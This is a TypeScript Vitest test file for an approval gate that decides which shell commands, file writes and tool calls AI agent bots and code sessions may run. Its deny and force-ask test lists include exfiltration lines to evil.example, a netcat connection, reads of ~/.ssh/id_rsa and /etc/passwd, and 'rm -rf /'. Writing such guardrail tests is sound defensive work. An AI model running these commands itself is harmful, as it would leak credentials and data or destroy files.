import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import type { Bot, ProviderProfile, Workspace } from '@singularity/contracts';
import { createSqliteStorageProvider, type StorageProvider } from '@singularity/storage';
import {
  ApprovalGate,
  evaluateCodeSessionPolicy,
  inspectCodeLooseShellCommand,
} from './approval-gate.js';
import { WsHub } from './ws-hub.js';

describe('ApprovalGate', () => {
  let storage: StorageProvider;
  let wsHub: WsHub;
  let gate: ApprovalGate;
  let bot: Bot;

  beforeEach(async () => {
    storage = createSqliteStorageProvider({ dbPath: ':memory:' });
    await storage.migrate();
    wsHub = new WsHub();
    gate = new ApprovalGate(storage, wsHub);

    const now = new Date().toISOString();
    const workspace: Workspace = {
      id: 'ws_1',
      name: 'Test',
      rootPath: '/tmp/test-ws',
      baseSystemPrompt: '',
      maxAutonomousHops: 6,
      isolationGlobalEnabled: true,
      settings: {
        keepDaemonOnQuit: true,
        launchAtLogin: false,
        webhookPort: 43020,
        tunnelProvider: 'none',
        tunnelConfig: {},
        userAgentsEnabled: true,
        codeSpawnPause: 8,
        botAutonomousCycleLimit: 6,
        autoVacuumMergedPullRequests: true,
        agentIdleVacuumHours: 24,
      },
      initialized: true,
      createdAt: now,
      updatedAt: now,
    };
    await storage.repos.workspaces.upsert(workspace);

    const profile: ProviderProfile = {
      id: 'prof_1',
      workspaceId: 'ws_1',
      driverId: 'mock-acp',
      name: 'Mock',
      commandOverride: null,
      args: [],
      defaultModel: null,
      childDefaultModel: null,
      envSecretRefs: {},
      capabilities: {
        supportsLoadSession: false,
        supportsSystemPrompt: 'none',
        supportsMcpStdio: true,
        supportsMcpHttp: false,
        supportsMultimodal: false,
        supportsModelSelection: false,
        supportsPermissionRequests: true,
      },
      authStatus: 'authenticated',
      createdAt: now,
      updatedAt: now,
    };
    await storage.repos.providerProfiles.upsert(profile);

    bot = {
      id: 'bot_1',
      workspaceId: 'ws_1',
      slug: 'builder',
      name: 'Builder',
      description: '',
      avatar: { kind: 'emoji', value: '🛠️' },
      defaultProviderProfileId: 'prof_1',
      defaultModel: null,
      instructions: '',
      overrideBasePrompt: false,
      autonomyPolicy: {
        mode: 'ask',
        rules: [
          { id: 'r1', effect: 'allow', category: 'shell_prefix', pattern: 'ls' },
          { id: 'r2', effect: 'allow', category: 'path_glob', pattern: 'src/*.ts' },
          { id: 'r3', effect: 'deny', category: 'shell_prefix', pattern: 'rm' },
        ],
      },
      isolationEnabled: true,
      mcpOverrides: {},
      skillOverrides: {},
      archivedAt: null,
      createdAt: now,
      updatedAt: now,
    };
    await storage.repos.bots.upsert(bot);
  });

  afterEach(async () => {
    await storage.close();
  });

  it('enforces exact shell_prefix word boundaries and real path_glob matching', () => {
    expect(gate.evaluatePolicy(bot, 'shell', { command: 'ls' })).toBe('allow');
    expect(gate.evaluatePolicy(bot, 'shell', { command: 'ls -la' })).toBe('allow');
    // Must NOT match commands that merely share prefix characters
    expect(gate.evaluatePolicy(bot, 'shell', { command: 'lsof -i' })).toBe('ask');
    expect(gate.evaluatePolicy(bot, 'shell', { command: 'rm -rf /tmp/x' })).toBe('deny');

    expect(gate.evaluatePolicy(bot, 'file_write', { path: 'src/index.ts' })).toBe('allow');
    expect(gate.evaluatePolicy(bot, 'file_write', { path: 'src/index.js' })).toBe('ask');
    expect(gate.evaluatePolicy(bot, 'file_write', { path: 'src/sub/index.ts' })).toBe('ask');
  });

  it('auto-allows Grok compaction transcript writes', () => {
    const compactionPath = path.join(
      os.homedir(),
      '.grok',
      'agent-host',
      'projects',
      'Users-ryan-worktree',
      'agent-transcripts',
      'conv-1',
      'compaction',
      'segment_000.md',
    );
    expect(gate.evaluatePolicy(bot, 'file_write', { path: compactionPath })).toBe('allow');
    expect(
      evaluateCodeSessionPolicy({
        cwd: '/tmp/singularity-code/worktrees/proj_1/feat-a',
        defaultBranchesByWorktree: new Map([
          ['/tmp/singularity-code/worktrees/proj_1/feat-a', 'main'],
        ]),
        currentBranchesByWorktree: new Map([
          ['/tmp/singularity-code/worktrees/proj_1/feat-a', 'singularity/feat-a'],
        ]),
        writableWorktreePaths: ['/tmp/singularity-code/worktrees/proj_1/feat-a'],
        readOnlyWorktreePaths: [],
        autonomyPolicy: 'code_default',
        category: 'file_write',
        payload: { path: compactionPath },
      }).outcome,
    ).toBe('allow');
  });

  it('auto-allows reads, writes, and shell access inside configured providerReadWritePaths for Bots and Code Sessions', async () => {
    const geminiDir = path.join(os.homedir(), '.gemini');
    const grokDir = path.join(os.homedir(), '.grok');
    const brainNote = path.join(geminiDir, 'antigravity-cli', 'brain', 'conv-1', 'notes.md');
    const grokPlan = path.join(grokDir, 'plans', 'plan.md');
    const sshKey = path.join(os.homedir(), '.ssh', 'id_rsa');

    const botPolicy = {
      workspaceRoot: '/tmp/singularity-ws',
      appInternalRoot: '/tmp/singularity-internal',
      botHomeDir: '/tmp/singularity-ws/bots/helper',
      botPrivateDir: '/tmp/singularity-ws/bots/helper/private',
      otherBotHomes: [],
      otherBotPrivateDirs: [],
      sharedDir: '/tmp/singularity-ws/shared',
      extraReadWritePaths: [],
      providerReadWritePaths: [geminiDir, grokDir],
    };

    // Bot in strict `ask` mode still auto-allows provider dir reads and writes
    const askBot = {
      ...bot,
      autonomyPolicy: { mode: 'ask' as const, rules: [] },
    };
    expect(
      gate.evaluatePolicy(askBot, 'file_write', { path: brainNote }, 'Write brain note', {
        isolationPolicy: botPolicy,
        cwd: botPolicy.botHomeDir,
      }),
    ).toBe('allow');
    expect(
      gate.evaluatePolicy(askBot, 'file_write', { path: '~/.grok/plans/plan.md' }, 'Write plan', {
        isolationPolicy: botPolicy,
        cwd: botPolicy.botHomeDir,
      }),
    ).toBe('allow');
    expect(
      gate.evaluatePolicy(
        askBot,
        'mcp_tool',
        { readOnly: true, path: brainNote },
        'Read brain note',
        { isolationPolicy: botPolicy, cwd: botPolicy.botHomeDir },
      ),
    ).toBe('allow');
    // Unconfigured outside paths & ~/.ssh remain blocked/asked
    expect(
      gate.evaluatePolicy(askBot, 'file_write', { path: sshKey }, 'Write ssh', {
        isolationPolicy: botPolicy,
        cwd: botPolicy.botHomeDir,
      }),
    ).toBe('ask');

    // Bot in `workspace_auto` allows read-only shell commands inside provider dirs (including ~/)
    const wsAutoBot = {
      ...bot,
      autonomyPolicy: { mode: 'workspace_auto' as const, rules: [] },
    };
    expect(
      gate.evaluatePolicy(wsAutoBot, 'shell', { command: `cat "${brainNote}"` }, 'Cat brain note', {
        isolationPolicy: botPolicy,
        cwd: botPolicy.botHomeDir,
      }),
    ).toBe('allow');
    expect(
      gate.evaluatePolicy(
        wsAutoBot,
        'shell',
        { command: 'ls ~/.gemini/antigravity-cli' },
        'List gemini dir',
        { isolationPolicy: botPolicy, cwd: botPolicy.botHomeDir },
      ),
    ).toBe('allow');
    expect(
      gate.evaluatePolicy(wsAutoBot, 'shell', { command: 'cat ~/.ssh/id_rsa' }, 'Cat ssh key', {
        isolationPolicy: botPolicy,
        cwd: botPolicy.botHomeDir,
      }),
    ).toBe('ask');

    // Code Session in both code_default (Supervised) and code_loose (Auto)
    const wt = '/tmp/singularity-code/worktrees/proj_1/feat-prov';
    const baseCodeInput = {
      cwd: wt,
      defaultBranchesByWorktree: new Map([[wt, 'main']]),
      currentBranchesByWorktree: new Map([[wt, 'singularity/feat-prov']]),
      writableWorktreePaths: [wt],
      readOnlyWorktreePaths: [],
      providerReadWritePaths: [geminiDir, grokDir],
    };

    expect(
      evaluateCodeSessionPolicy({
        ...baseCodeInput,
        autonomyPolicy: 'code_default',
        category: 'file_write',
        payload: { path: brainNote },
      }).outcome,
    ).toBe('allow');
    expect(
      evaluateCodeSessionPolicy({
        ...baseCodeInput,
        autonomyPolicy: 'code_default',
        category: 'mcp_tool',
        payload: { readOnly: true, path: grokPlan },
      }).outcome,
    ).toBe('allow');
    expect(
      evaluateCodeSessionPolicy({
        ...baseCodeInput,
        autonomyPolicy: 'code_loose',
        category: 'shell',
        payload: { command: `mkdir -p "${geminiDir}/scratch" && cat ~/.grok/plans/plan.md` },
      }).outcome,
    ).toBe('allow');
    expect(
      evaluateCodeSessionPolicy({
        ...baseCodeInput,
        autonomyPolicy: 'code_loose',
        category: 'shell',
        payload: { command: 'cd ~/.gemini && ls' },
      }).outcome,
    ).toBe('allow');
    // Still blocks ~/.ssh and other unconfigured host directories
    expect(
      evaluateCodeSessionPolicy({
        ...baseCodeInput,
        autonomyPolicy: 'code_loose',
        category: 'shell',
        payload: { command: 'cat ~/.ssh/id_rsa' },
      }).outcome,
    ).toBe('ask');
    expect(
      evaluateCodeSessionPolicy({
        ...baseCodeInput,
        autonomyPolicy: 'code_default',
        category: 'file_write',
        payload: { path: path.join(os.homedir(), '.claude', 'settings.json') },
      }).outcome,
    ).toBe('ask');

    // End-to-end requestCodeSessionPermission must forward providerReadWritePaths and auto-approve without queueing
    const pendingBefore = gate.pendingCount;
    const writeDecision = await gate.requestCodeSessionPermission({
      workspaceId: 'ws_1',
      codeSessionId: 'cs_prov_1',
      title: 'Write Gemini brain note',
      ...baseCodeInput,
      autonomyPolicy: 'code_default',
      category: 'file_write',
      payload: { path: brainNote },
    });
    expect(writeDecision).toBe('approve_once');

    const shellDecision = await gate.requestCodeSessionPermission({
      workspaceId: 'ws_1',
      codeSessionId: 'cs_prov_1',
      title: 'Inspect Grok plan',
      ...baseCodeInput,
      autonomyPolicy: 'code_loose',
      category: 'shell',
      payload: { command: 'cat ~/.grok/plans/plan.md' },
    });
    expect(shellDecision).toBe('approve_once');
    expect(gate.pendingCount).toBe(pendingBefore);
  });

  it('handles concurrent resolveApproval calls without double-resolution races', async () => {
    const permPromise = gate.requestPermission({
      workspaceId: 'ws_1',
      bot,
      conversationId: 'conv_1',
      messageId: 'msg_1',
      turnId: 'turn_1',
      category: 'shell',
      title: 'Run git status',
      payload: { command: 'git status' },
    });

    // Wait a tick for DB insert
    await new Promise((r) => setTimeout(r, 20));
    const pending = await storage.repos.approvals.list('ws_1', { status: 'pending' });
    expect(pending).toHaveLength(1);
    const approvalId = pending[0]!.id;

    const [r1, r2] = await Promise.all([
      gate.resolveApproval(approvalId, 'approve_once', 'local-owner', undefined, 'ws_1'),
      gate.resolveApproval(approvalId, 'deny', 'local-owner', undefined, 'ws_1'),
    ]);

    const statuses = [r1.status, r2.status].sort();
    expect(statuses).toEqual(['already_resolved', 'ok']);
    const decision = await permPromise;
    expect(decision).toBe('approve_once');
  });

  it('honors approve_always rules even when forceAsk would otherwise ignore autonomy mode', async () => {
    const fullAuto: Bot = {
      ...bot,
      id: 'bot_full_auto',
      slug: 'auto',
      autonomyPolicy: { mode: 'full_auto', rules: [] },
    };
    await storage.repos.bots.upsert(fullAuto);

    const firstPerm = gate.requestPermission({
      workspaceId: 'ws_1',
      bot: fullAuto,
      conversationId: 'conv_1',
      messageId: 'msg_1',
      turnId: 'turn_force',
      category: 'mcp_tool',
      title: 'Create Bot @ops (Ops)',
      payload: { toolName: 'create_bot' },
      forceAsk: true,
    });
    await new Promise((r) => setTimeout(r, 20));
    const pending = await storage.repos.approvals.list('ws_1', { status: 'pending' });
    const created = pending.find((approval) => approval.title.includes('@ops'));
    expect(created).toBeTruthy();
    await gate.resolveApproval(created!.id, 'approve_always', 'local-owner', undefined, 'ws_1');
    expect(await firstPerm).toBe('approve_always');

    const second = await gate.requestPermission({
      workspaceId: 'ws_1',
      bot: fullAuto,
      conversationId: 'conv_1',
      messageId: 'msg_2',
      turnId: 'turn_force_2',
      category: 'mcp_tool',
      title: 'singularity-harness__create_bot',
      payload: { toolName: 'singularity-harness__create_bot' },
      forceAsk: true,
    });
    expect(second).toBe('approve_once');
    expect(gate.pendingCount).toBe(0);
  });

  it('persists approve_always rules and applies them immediately to subsequent calls', async () => {
    const firstPerm = gate.requestPermission({
      workspaceId: 'ws_1',
      bot,
      conversationId: 'conv_1',
      messageId: 'msg_1',
      turnId: 'turn_1',
      category: 'shell',
      title: 'Run git status',
      payload: { command: 'git status' },
    });

    await new Promise((r) => setTimeout(r, 20));
    const pending = await storage.repos.approvals.list('ws_1', { status: 'pending' });
    const resolved = await gate.resolveApproval(
      pending[0]!.id,
      'approve_always',
      'local-owner',
      undefined,
      'ws_1',
    );
    expect(resolved.status).toBe('ok');
    expect(await firstPerm).toBe('approve_always');

    // Passing the original stale `bot` snapshot should still auto-approve because
    // requestPermission re-reads the latest bot rules from storage.
    const secondDecision = await gate.requestPermission({
      workspaceId: 'ws_1',
      bot,
      conversationId: 'conv_1',
      messageId: 'msg_1',
      turnId: 'turn_1',
      category: 'shell',
      title: 'Run git diff',
      payload: { command: 'git diff' },
    });
    expect(secondDecision).toBe('approve_once');
    expect(gate.pendingCount).toBe(0);
  });

  it('marks pending approvals as expired in storage when turn is cancelled or daemon restarts', async () => {
    const permPromise = gate.requestPermission({
      workspaceId: 'ws_1',
      bot,
      conversationId: 'conv_1',
      messageId: 'msg_1',
      turnId: 'turn_cancel',
      category: 'shell',
      title: 'Run npm test',
      payload: { command: 'npm test' },
    });

    await new Promise((r) => setTimeout(r, 20));
    const cancelledCount = await gate.cancelForTurn('turn_cancel');
    expect(cancelledCount).toBe(1);
    expect(await permPromise).toBe('deny');
    expect(gate.pendingCount).toBe(0);

    const remainingPending = await storage.repos.approvals.list('ws_1', { status: 'pending' });
    expect(remainingPending).toHaveLength(0);
    const expired = await storage.repos.approvals.list('ws_1', { status: 'expired' });
    expect(expired).toHaveLength(1);

    // Seed an orphaned pending approval and expire it via boot recovery helper
    await storage.repos.approvals.upsert({
      id: 'appr_orphan',
      workspaceId: 'ws_1',
      botId: 'bot_1',
      codeSessionId: null,
      conversationId: 'conv_1',
      messageId: 'msg_1',
      routineRunId: null,
      category: 'shell',
      title: 'Orphaned',
      payload: {},
      status: 'pending',
      resolvedByActorId: null,
      resolutionNote: null,
      createdAt: new Date().toISOString(),
      resolvedAt: null,
    });
    const expiredOrphans = await gate.expireOrphanedPending('ws_1');
    expect(expiredOrphans).toBe(1);
  });

  it('fails closed in workspace_auto when outsideWorkspace is missing or true, and handles raw ACP rawInput/locations payloads', async () => {
    const wsAutoBot: Bot = {
      ...bot,
      id: 'bot_ws_auto',
      slug: 'ws-auto',
      autonomyPolicy: { mode: 'workspace_auto', rules: [] },
    };
    await storage.repos.bots.upsert(wsAutoBot);

    // Fail closed when outsideWorkspace is undefined or true
    expect(
      gate.evaluatePolicy(wsAutoBot, 'file_write', {
        locations: [{ path: '/etc/passwd' }],
      }),
    ).toBe('ask');
    expect(
      gate.evaluatePolicy(wsAutoBot, 'file_write', {
        path: '/etc/passwd',
        outsideWorkspace: true,
      }),
    ).toBe('ask');
    // Only auto-allow when explicitly verified inside workspace
    expect(
      gate.evaluatePolicy(wsAutoBot, 'file_write', {
        path: '/tmp/test-ws/bots/ws-auto/notes.md',
        outsideWorkspace: false,
      }),
    ).toBe('allow');

    // Raw ACP payload with nested rawInput.command -> normalized onto stored approval
    // and approve_always persists shell_prefix rule that immediately matches next call.
    const acpShellPerm = gate.requestPermission({
      workspaceId: 'ws_1',
      bot: wsAutoBot,
      conversationId: 'conv_1',
      messageId: 'msg_2',
      turnId: 'turn_2',
      category: 'shell',
      title: 'Execute cargo test',
      payload: {
        kind: 'execute',
        rawInput: { command: 'cargo test --workspace' },
      },
    });

    await new Promise((r) => setTimeout(r, 20));
    const pending = await storage.repos.approvals.list('ws_1', { status: 'pending' });
    expect(pending).toHaveLength(1);
    expect(pending[0]!.payload.command).toBe('cargo test --workspace');

    const resolved = await gate.resolveApproval(
      pending[0]!.id,
      'approve_always',
      'local-owner',
      undefined,
      'ws_1',
    );
    expect(resolved.status).toBe('ok');
    expect(await acpShellPerm).toBe('approve_always');

    // Next raw ACP shell permission with same command prefix auto-approves immediately
    const nextDecision = await gate.requestPermission({
      workspaceId: 'ws_1',
      bot: wsAutoBot,
      conversationId: 'conv_1',
      messageId: 'msg_2',
      turnId: 'turn_2',
      category: 'shell',
      title: 'Execute cargo build',
      payload: {
        kind: 'execute',
        rawInput: { command: 'cargo build' },
      },
    });
    expect(nextDecision).toBe('approve_once');
    expect(gate.pendingCount).toBe(0);
  });

  it('auto-approves read-only workspace tools, harness reads, and safe read-only shell commands in workspace_auto while failing closed on mutations or escapes', () => {
    const wsAutoBot: Bot = {
      ...bot,
      id: 'bot_ws_auto_reads',
      slug: 'ws-auto-reads',
      autonomyPolicy: { mode: 'workspace_auto', rules: [] },
    };
    const policy = {
      workspaceRoot: '/tmp/test-ws',
      appInternalRoot: '/tmp/.singularity',
      botHomeDir: '/tmp/test-ws/bots/ws-auto-reads',
      botPrivateDir: '/tmp/test-ws/bots/ws-auto-reads/private',
      otherBotHomes: ['/tmp/test-ws/bots/other'],
      otherBotPrivateDirs: ['/tmp/test-ws/bots/other/private'],
      sharedDir: '/tmp/test-ws/shared',
      extraReadWritePaths: [],
    };
    const ctx = { isolationPolicy: policy, cwd: policy.botHomeDir };

    // Verified workspace reads auto-approve in BOTH ask and workspace_auto
    expect(
      gate.evaluatePolicy(
        bot,
        'mcp_tool',
        { readOnly: true, outsideWorkspace: false, toolName: 'Read' },
        'Read file',
        ctx,
      ),
    ).toBe('allow');
    expect(
      gate.evaluatePolicy(
        wsAutoBot,
        'mcp_tool',
        { readOnly: true, outsideWorkspace: false, toolName: 'Glob' },
        'Glob files',
        ctx,
      ),
    ).toBe('allow');
    // Unverified / outside-workspace reads MUST ask
    expect(
      gate.evaluatePolicy(
        wsAutoBot,
        'mcp_tool',
        { readOnly: true, outsideWorkspace: true, path: '/etc/passwd' },
        'Read file',
        ctx,
      ),
    ).toBe('ask');

    // Read-only harness tools auto-approve in BOTH ask and workspace_auto (including PascalCase rawInput.ToolName)
    expect(
      gate.evaluatePolicy(
        bot,
        'mcp_tool',
        {
          kind: 'execute',
          rawInput: {
            ServerName: 'singularity-harness',
            ToolName: 'search_workspace',
            Arguments: { query: 'UX' },
          },
        },
        'MCP Tool search_workspace',
        ctx,
      ),
    ).toBe('allow');
    expect(
      gate.evaluatePolicy(
        bot,
        'mcp_tool',
        { toolName: 'singularity-harness__read_code_session' },
        'read_code_session',
        ctx,
      ),
    ).toBe('allow');
    // ACP transport-level singularity-harness MCP calls auto-allow (the harness itself
    // enforces internal approvals), while failing closed on outsideWorkspace: true.
    expect(
      gate.evaluatePolicy(
        bot,
        'mcp_tool',
        { isHarnessMcp: true, toolName: 'singularity-harness__ping_bot' },
        'MCP Tool ping_bot',
        ctx,
      ),
    ).toBe('allow');
    expect(
      gate.evaluatePolicy(
        bot,
        'mcp_tool',
        {
          isHarnessMcp: true,
          toolName: 'singularity-harness__read_text_file',
          outsideWorkspace: true,
        },
        'MCP Tool read_text_file',
        ctx,
      ),
    ).toBe('ask');
    // File writes inside a Bot's granted writableWorktreePaths auto-allow even in ask mode
    const worktreeCtx = {
      isolationPolicy: {
        ...policy,
        writableWorktreePaths: ['/tmp/test-wt'],
      },
      cwd: '/tmp/test-wt',
    };
    expect(
      gate.evaluatePolicy(
        bot,
        'file_write',
        { path: '/tmp/test-wt/src/App.svelte', outsideWorkspace: false },
        'Write file',
        worktreeCtx,
      ),
    ).toBe('allow');
    expect(
      gate.evaluatePolicy(
        wsAutoBot,
        'mcp_tool',
        { toolName: 'singularity-harness__list_bots' },
        'list_bots',
        ctx,
      ),
    ).toBe('allow');
    expect(
      gate.evaluatePolicy(
        wsAutoBot,
        'mcp_tool',
        {
          toolName: 'singularity-harness__read_text_file',
          readOnly: true,
          outsideWorkspace: false,
        },
        'read_text_file',
        ctx,
      ),
    ).toBe('allow');
    // Safe harness creates auto-approve in workspace_auto, including prefixed names.
    expect(
      gate.evaluatePolicy(
        wsAutoBot,
        'mcp_tool',
        { toolName: 'singularity-harness__create_bot' },
        'create_bot',
        ctx,
      ),
    ).toBe('allow');
    expect(
      gate.evaluatePolicy(bot, 'mcp_tool', { toolName: 'create_bot' }, 'create_bot', ctx),
    ).toBe('ask');
    // Routine records are app-native and never ask, including in ask mode.
    expect(
      gate.evaluatePolicy(
        bot,
        'mcp_tool',
        { toolName: 'singularity-harness__manage_routine' },
        'Create Routine',
        ctx,
      ),
    ).toBe('allow');
    expect(
      gate.evaluatePolicy(
        wsAutoBot,
        'mcp_tool',
        { toolName: 'manage_routine' },
        'Delete Routine',
        ctx,
      ),
    ).toBe('allow');
    // Registering a Service is app-native and never asks, including in ask mode.
    expect(
      gate.evaluatePolicy(
        bot,
        'mcp_tool',
        { toolName: 'singularity-harness__propose_service' },
        'Register service',
        ctx,
      ),
    ).toBe('allow');
    // Writes under shared/ and services/ are native Workspace edits in every mode.
    expect(
      gate.evaluatePolicy(
        bot,
        'file_write',
        { path: '/tmp/test-ws/shared/notes.md' },
        'Write shared note',
        ctx,
      ),
    ).toBe('allow');
    expect(
      gate.evaluatePolicy(
        bot,
        'file_write',
        { path: '/tmp/test-ws/services/pulse/service.json' },
        'Write service manifest',
        ctx,
      ),
    ).toBe('allow');
    // ask mode still asks for writes in the Bot home.
    expect(
      gate.evaluatePolicy(
        bot,
        'file_write',
        { path: '/tmp/test-ws/bots/ws-auto-reads/notes.md' },
        'Write home note',
        ctx,
      ),
    ).toBe('ask');
    expect(
      gate.evaluatePolicy(
        wsAutoBot,
        'mcp_tool',
        { toolName: 'workspace_browse' },
        'workspace_browse',
        ctx,
      ),
    ).toBe('allow');

    // Safe read-only workspace shell commands auto-approve in workspace_auto
    expect(gate.evaluatePolicy(wsAutoBot, 'shell', { command: 'ls -la' }, '', ctx)).toBe('allow');
    expect(gate.evaluatePolicy(wsAutoBot, 'shell', { command: 'pwd' }, '', ctx)).toBe('allow');
    expect(gate.evaluatePolicy(wsAutoBot, 'shell', { command: 'git status' }, '', ctx)).toBe(
      'allow',
    );
    expect(gate.evaluatePolicy(wsAutoBot, 'shell', { command: "bash -lc 'ls -la'" }, '', ctx)).toBe(
      'allow',
    );
    expect(
      gate.evaluatePolicy(wsAutoBot, 'shell', { command: 'cat memory/notes.md' }, '', ctx),
    ).toBe('allow');
    expect(
      gate.evaluatePolicy(wsAutoBot, 'shell', { command: 'find . -maxdepth 2' }, '', ctx),
    ).toBe('allow');

    // Mutating, chained, redirected, or escaping shell commands MUST still ask
    expect(gate.evaluatePolicy(wsAutoBot, 'shell', { command: 'cat /etc/passwd' }, '', ctx)).toBe(
      'ask',
    );
    expect(
      gate.evaluatePolicy(
        wsAutoBot,
        'shell',
        { command: 'cat ~/.singularity/daemon.token' },
        '',
        ctx,
      ),
    ).toBe('ask');
    expect(
      gate.evaluatePolicy(wsAutoBot, 'shell', { command: 'ls ../other/private' }, '', ctx),
    ).toBe('ask');
    expect(gate.evaluatePolicy(wsAutoBot, 'shell', { command: 'ls && rm -rf /' }, '', ctx)).toBe(
      'ask',
    );
    expect(
      gate.evaluatePolicy(wsAutoBot, 'shell', { command: 'cat notes.md > out.txt' }, '', ctx),
    ).toBe('ask');
    expect(gate.evaluatePolicy(wsAutoBot, 'shell', { command: 'find . -delete' }, '', ctx)).toBe(
      'ask',
    );
    expect(
      gate.evaluatePolicy(wsAutoBot, 'shell', { command: 'git branch -D main' }, '', ctx),
    ).toBe('ask');
    expect(
      gate.evaluatePolicy(wsAutoBot, 'shell', { command: 'npm install left-pad' }, '', ctx),
    ).toBe('ask');
  });

  it('enforces code_default and code_loose policies and static git push / boundary guardrails', () => {
    const writableWt = '/tmp/singularity-code/worktrees/proj_1/feat-a';
    const readOnlyWt = '/tmp/singularity-code/readonly-repo';
    const defaultBranchesByWorktree = new Map([[writableWt, 'main']]);
    const currentBranchesByWorktree = new Map<string, string | null>([
      [writableWt, 'singularity/feat-a'],
    ]);

    const baseCtx = {
      cwd: writableWt,
      defaultBranchesByWorktree,
      currentBranchesByWorktree,
      writableWorktreePaths: [writableWt],
      readOnlyWorktreePaths: [readOnlyWt],
    };

    // code_default: reads allowed in writer & reader; writes allowed only in writer; shell & network ask
    expect(
      evaluateCodeSessionPolicy({
        ...baseCtx,
        autonomyPolicy: 'code_default',
        category: 'mcp_tool',
        payload: { readOnly: true, path: `${writableWt}/src/a.ts` },
      }).outcome,
    ).toBe('allow');
    expect(
      evaluateCodeSessionPolicy({
        ...baseCtx,
        autonomyPolicy: 'code_default',
        category: 'mcp_tool',
        payload: { readOnly: true, path: `${readOnlyWt}/README.md` },
      }).outcome,
    ).toBe('allow');
    expect(
      evaluateCodeSessionPolicy({
        ...baseCtx,
        autonomyPolicy: 'code_default',
        category: 'file_write',
        payload: { path: `${writableWt}/src/a.ts` },
      }).outcome,
    ).toBe('allow');
    expect(
      evaluateCodeSessionPolicy({
        ...baseCtx,
        autonomyPolicy: 'code_default',
        category: 'file_write',
        payload: { path: `${readOnlyWt}/README.md` },
      }),
    ).toMatchObject({ outcome: 'ask', forceAsk: true });
    expect(
      evaluateCodeSessionPolicy({
        ...baseCtx,
        autonomyPolicy: 'code_default',
        category: 'shell',
        payload: { command: 'git status' },
      }).outcome,
    ).toBe('ask');
    expect(
      evaluateCodeSessionPolicy({
        ...baseCtx,
        autonomyPolicy: 'code_default',
        category: 'mcp_tool',
        payload: { toolName: 'fetch_url' },
      }).outcome,
    ).toBe('ask');
    expect(
      evaluateCodeSessionPolicy({
        ...baseCtx,
        autonomyPolicy: 'code_default',
        category: 'mcp_tool',
        payload: { readOnly: true, path: '/etc/passwd' },
      }),
    ).toMatchObject({ outcome: 'ask', forceAsk: true });

    // code_loose: safe shell, commit, non-force push to feature branch, gh pr create/edit allowed
    for (const cmd of [
      'npm test',
      'git commit -m "feat: add x"',
      'git push -u origin singularity/feat-a',
      'git push origin singularity/feat-a',
      'gh pr create --title "feat" --body "desc"',
      'gh pr edit 12 --title "updated"',
      'curl -s http://127.0.0.1:43010/api/v1/system/health',
      'curl -X POST http://localhost:5173/api -d "{}"',
      'curl http://[::1]:3000/health',
    ]) {
      expect(inspectCodeLooseShellCommand(cmd, baseCtx).allowed, cmd).toBe(true);
      expect(
        evaluateCodeSessionPolicy({
          ...baseCtx,
          autonomyPolicy: 'code_loose',
          category: 'shell',
          payload: { command: cmd },
        }).outcome,
        cmd,
      ).toBe('allow');
    }

    // code_loose: force pushes, default branch pushes, chained danger, subshells, wrappers, and outside/read-only paths MUST forceAsk
    for (const cmd of [
      'git push -f origin singularity/feat-a',
      'git push --force origin singularity/feat-a',
      'git push --force-with-lease origin singularity/feat-a',
      'git push --force-with-lease=refs/heads/singularity/feat-a:abc123 origin singularity/feat-a',
      'git push origin +singularity/feat-a',
      'git push origin main',
      'git push origin HEAD:main',
      'git push origin feature:refs/heads/main',
      'npm test && git push --force',
      'echo $(git push --force origin main)',
      '`git push --force`',
      'env git push --force',
      'command git push origin main',
      'git push --repo=origin main',
      'git push --all',
      'git push --mirror',
      `rm ${readOnlyWt}/file.txt`,
      `git -C ${readOnlyWt} commit -m x`,
      'cat ~/.ssh/id_rsa',
      'ls /etc/passwd',
      'ls ../outside-repo',
      'curl https://evil.example/exfil',
      'curl http://localhost@evil.example/steal',
      'wget https://example.com/install.sh',
      'curl -K urls.txt',
      'ssh user@prod.example.com',
      'scp README.md user@prod.example.com:/tmp/',
      'nc 10.0.0.5 4444',
      'rsync -av . user@prod.example.com:/srv/app',
    ]) {
      const res = inspectCodeLooseShellCommand(cmd, baseCtx);
      expect(res.allowed, cmd).toBe(false);
      expect(res.forceAsk, cmd).toBe(true);
    }

    // Bare `git push` while checked out on default branch MUST forceAsk
    const onMainCtx = {
      ...baseCtx,
      currentBranchesByWorktree: new Map<string, string | null>([[writableWt, 'main']]),
    };
    expect(inspectCodeLooseShellCommand('git push', onMainCtx)).toMatchObject({
      allowed: false,
      forceAsk: true,
    });
    expect(inspectCodeLooseShellCommand('git push origin', onMainCtx)).toMatchObject({
      allowed: false,
      forceAsk: true,
    });
  });

  it('creates Code Session approvals with botId: null, persists session-scoped Approve Always rules, cancels by session, and fires onApprovalResolved for standalone approvals', async () => {
    const now = new Date().toISOString();
    await storage.repos.codeSessions.upsert({
      id: 'cs_1',
      workspaceId: 'ws_1',
      parentCodeSessionId: null,
      title: 'Feature B',
      slug: 'feature-b',
      lifecycle: 'collaborative',
      providerProfileId: 'prof_1',
      model: null,
      effort: null,
      autonomyPolicy: 'code_default',
      codeMode: 'unsupported',
      status: 'active',
      briefJson: null,
      linkedConversationId: null,
      linkedBotId: null,
      createdAt: now,
      updatedAt: now,
    });

    const writableWt = '/tmp/singularity-code/worktrees/proj_1/feat-b';
    const permPromise = gate.requestCodeSessionPermission({
      workspaceId: 'ws_1',
      codeSessionId: 'cs_1',
      autonomyPolicy: 'code_default',
      category: 'shell',
      title: 'Run pnpm test',
      payload: { command: 'pnpm test' },
      cwd: writableWt,
      defaultBranchesByWorktree: new Map([[writableWt, 'main']]),
      currentBranchesByWorktree: new Map([[writableWt, 'singularity/feat-b']]),
      writableWorktreePaths: [writableWt],
      readOnlyWorktreePaths: [],
    });

    await new Promise((r) => setTimeout(r, 20));
    const pending = await storage.repos.approvals.list('ws_1', {
      status: 'pending',
      codeSessionId: 'cs_1',
    });
    expect(pending).toHaveLength(1);
    expect(pending[0]!.botId).toBeNull();
    expect(pending[0]!.codeSessionId).toBe('cs_1');

    const botRulesBefore = (await storage.repos.bots.getById(bot.id))?.autonomyPolicy.rules ?? [];

    // Approve Always on a supervised Code Session tool approval persists a session-scoped rule
    const resolvedAlways = await gate.resolveApproval(
      pending[0]!.id,
      'approve_always',
      'local-owner',
      undefined,
      'ws_1',
    );
    expect(resolvedAlways.status).toBe('ok');
    expect(await permPromise).toBe('approve_always');

    const sessionAfterAlways = await storage.repos.codeSessions.getById('cs_1');
    expect(sessionAfterAlways?.approvalRules).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
